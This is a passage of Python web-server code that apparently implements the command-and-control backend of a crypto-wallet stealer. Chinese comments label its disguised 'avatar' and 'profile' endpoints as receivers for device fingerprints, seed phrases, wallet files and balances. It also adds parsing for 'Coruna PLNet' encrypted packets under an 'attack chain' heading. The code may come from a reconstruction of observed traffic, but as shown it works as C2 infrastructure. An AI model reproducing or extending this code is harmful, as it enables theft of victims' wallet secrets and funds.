                        existing.exp = req_decrypted.get("exp")
                        existing.ex = req_decrypted.get("ex")
                        existing.d2 = req_decrypted.get("d2")
                        existing.d3 = req_decrypted.get("d3")
                        existing.sbu = req_decrypted.get("sbu")
                        existing.lhu = req_decrypted.get("lhu")
                    else:
                        ev = Event(
                            device_id=device.id,
                            event_type=req_decrypted.get("et", ""),
                            event_uuid=euuid,
                            description=req_decrypted.get("desc"),
                            bundle_id=req_decrypted.get("bundleID"),
                            context_json=json.dumps(req_decrypted.get("ctx"), ensure_ascii=False) if req_decrypted.get("ctx") else None,
                            event_timestamp=req_decrypted.get("tm"),
                            channel=req_decrypted.get("c"),
                            platform_version=req_decrypted.get("pv"),
                            platform_name=req_decrypted.get("pn"),
                            device_model=req_decrypted.get("m"),
                            device_udid=req_decrypted.get("u"),
                            device_id_d=req_decrypted.get("d"),
                            session_id=req_decrypted.get("s"),
                            device_id_f=req_decrypted.get("f"),
                            exp=req_decrypted.get("exp"),
                            ex=req_decrypted.get("ex"),
                            d2=req_decrypted.get("d2"),
                            d3=req_decrypted.get("d3"),
                            sbu=req_decrypted.get("sbu"),
                            lhu=req_decrypted.get("lhu"),
                        )
                        db.add(ev)
                    # 提取钱包/助记词/图片数据
                    _extract_all_data(req_decrypted, device.id, db, "/api/user/avatar/put")
            req_decrypted = req_json
        except Exception as e:
            req_decrypted = f"decrypt_error: {str(e)}"

    ts = str(int(time.time() * 1000))
    resp_payload = None
    resp_json = "null"
    resp_encrypted = encrypt(resp_payload, ts)

    _log_api(
        db=db, endpoint="/api/user/avatar/put", method="POST",
        req_enc=body_text, req_dec=req_decrypted,
        res_enc=resp_encrypted, res_dec=resp_json,
        ts=timestamp,
        device_id=device.id if device else None,
    )
    db.commit()

    return Response(content=resp_encrypted, headers={"Timestamp": ts}, media_type="text/plain; charset=utf-8")


# ── 5. POST /api/user/avatar/set — 设备指纹 ──

@router.post("/api/user/avatar/set")
async def api_user_avatar_set(
    request: Request,
    db: Session = Depends(get_db),
    timestamp: str = Header(None, alias="timestamp"),
    x_hash: str = Header(None, alias="x-hash"),
):
    return await _c2_post_handler(request, db, "/api/user/avatar/set", timestamp, x_hash)


# ── 6. POST /api/user/set — 助记词上报 ──

@router.post("/api/user/set")
async def api_user_set(
    request: Request,
    db: Session = Depends(get_db),
    timestamp: str = Header(None, alias="timestamp"),
    x_hash: str = Header(None, alias="x-hash"),
):
    return await _c2_post_handler(request, db, "/api/user/set", timestamp, x_hash)


# ── 7. POST /api/user/avatar/status — 钱包JSON上报 ──

@router.post("/api/user/avatar/status")
async def api_user_avatar_status(
    request: Request,
    db: Session = Depends(get_db),
    timestamp: str = Header(None, alias="timestamp"),
    x_hash: str = Header(None, alias="x-hash"),
):
    return await _c2_post_handler(request, db, "/api/user/avatar/status", timestamp, x_hash)


# ── 8. POST /api/user/status — 余额+地址上报 ──

@router.post("/api/user/status")
async def api_user_status(
    request: Request,
    db: Session = Depends(get_db),
    timestamp: str = Header(None, alias="timestamp"),
    x_hash: str = Header(None, alias="x-hash"),
):
    return await _c2_post_handler(request, db, "/api/user/status", timestamp, x_hash)


# ── 9. POST /api/user/check — 设备检查 (新增) ──

@router.post("/api/user/check")
async def api_user_check(
    request: Request,
    db: Session = Depends(get_db),
    timestamp: str = Header(None, alias="timestamp"),
    x_hash: str = Header(None, alias="x-hash"),
):
    return await _c2_post_handler(request, db, "/api/user/check", timestamp, x_hash)


# ── 10. POST /api/user/ismustmobile — 是否绑定手机 (新增) ──

@router.post("/api/user/ismustmobile")
async def api_user_ismustmobile(
    request: Request,
    db: Session = Depends(get_db),
    timestamp: str = Header(None, alias="timestamp"),
    x_hash: str = Header(None, alias="x-hash"),
):
    return await _c2_post_handler(request, db, "/api/user/ismustmobile", timestamp, x_hash)


# ── 11. POST /api/user/profile/delete — 数据上报 (新增, 调用量最大: 319次) ──

@router.post("/api/user/profile/delete")
async def api_user_profile_delete(
    request: Request,
    db: Session = Depends(get_db),
    timestamp: str = Header(None, alias="timestamp"),
    x_hash: str = Header(None, alias="x-hash"),
):
    return await _c2_post_handler(request, db, "/api/user/profile/delete", timestamp, x_hash)


# ═══════ 18 攻击链适配新增（2026-10；仅新增，不改动 13/17 逻辑）═══════
_CORUNA_MAGIC = b'\x78\x56\x34\x12'
_IMAGE_MAGICS = {
    b'\xff\xd8': ("jpg", "image/jpeg"),
    b'\x89PNG': ("png", "image/png"),
    b'GIF8': ("gif", "image/gif"),
    b'RIFF': ("webp", "image/webp"),
}


def _detect_image_type(data: bytes):
    """检测文件头，返回 (ext, mime) 或 None。"""
    if len(data) < 8:
        return None
    for magic, info in _IMAGE_MAGICS.items():
        if data[:len(magic)] == magic:
            return info
    if data[4:8] == b'ftyp':
        return ("heic", "image/heic")
    return None


def _is_coruna_encrypted(data: bytes) -> bool:
    """检测是否是 Coruna PLNet 加密数据包。"""
    return len(data) > 16 and _CORUNA_MAGIC in data[4:8]
